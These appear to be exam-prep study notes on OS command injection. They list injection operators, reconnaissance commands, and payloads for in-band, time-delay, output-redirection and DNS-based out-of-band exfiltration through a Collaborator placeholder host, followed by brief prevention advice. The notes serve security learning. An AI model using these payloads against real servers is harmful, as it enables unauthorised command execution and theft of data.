# OS Command Injection: Technique Notes

> Attacker runs OS shell commands on the server. Usually full compromise. All techniques from the learning material as a fast exam flow.

---

## 0. Where to look
Any feature that shells out: stock/store lookups, feedback/email forms, ping/DNS tools, file/PDF/image processing, admin utilities. Inputs like `productId`, `storeID`, `email`, `name`, `filename`.

## 1. Injection operators
Put one of these before/after your command to break out:

| Operator | Works on | Notes |
|---|---|---|
| `&` | Win + Unix | async; trailing `&` separates from rest |
| `&&` | Win + Unix | run if previous ok |
| `|` | Win + Unix | pipe (reliable for simple case) |
| `||` | Win + Unix | run if previous fails (good for blind) |
| `;` | Unix | command separator |
| `\n` (0x0a) | Unix | newline separator |
| `` `cmd` `` / `$(cmd)` | Unix | inline substitution (for exfil) |

If input is inside quotes, close the quote first (`"` or `'`) before the metacharacter. Wrap both sides (`| cmd |`, `|| cmd ||`) so the injected command is cleanly isolated.

## 2. Useful commands
| | Linux | Windows |
|---|---|---|
| user | `whoami` | `whoami` |
| OS | `uname -a` | `ver` |
| net cfg | `ifconfig` | `ipconfig /all` |
| connections | `netstat -an` | `netstat -an` |
| processes | `ps -ef` | `tasklist` |

## 3. In-band (output returned) — simple case
Inject and read output directly:
```
storeID=1|whoami
& echo aiwefwlguh &
```

## 4. Blind — no output in response
**a) Time delay (confirm execution):**
```
& ping -c 10 127.0.0.1 &
x||ping -c 10 127.0.0.1||
```
~10s delay = injection works.

**b) Output redirection (recover output via a web-readable dir):**
```
|| whoami > /var/www/images/output.txt ||
```
then fetch the file through the app's image/file loader: `filename=output.txt`. Common web roots: `/var/www/static`, `/var/www/images`.

**c) Out-of-band (OAST) — DNS to Collaborator:**
```
& nslookup x.BURP-COLLABORATOR-SUBDOMAIN &
x||nslookup x.BURP-COLLABORATOR-SUBDOMAIN||
```
Use "Insert Collaborator payload", then Poll now → DNS hit confirms.

**d) OAST + data exfiltration (output in the DNS subdomain):**
```
& nslookup `whoami`.BURP-COLLABORATOR-SUBDOMAIN &
||nslookup `whoami`.BURP-COLLABORATOR-SUBDOMAIN||
```
Read the username from the subdomain in the Collaborator Description tab. (Windows: use `%COMPUTERNAME%` style or PowerShell subexpr; backticks are Unix.)

## 5. Exam one-liners
```
1|whoami                                  → simple output
x||ping -c 10 127.0.0.1||                 → blind time delay
||whoami>/var/www/images/out.txt||  + ?filename=out.txt   → blind output redirect
x||nslookup x.COLLAB||                    → blind OAST confirm
||nslookup `whoami`.COLLAB||              → blind OAST exfil
```

## 6. Prevention
Don't call OS commands from app code — use platform APIs. If unavoidable: strong input validation (allowlist, numeric-only, alphanumeric-only). **Never** try to sanitize by escaping shell metacharacters.
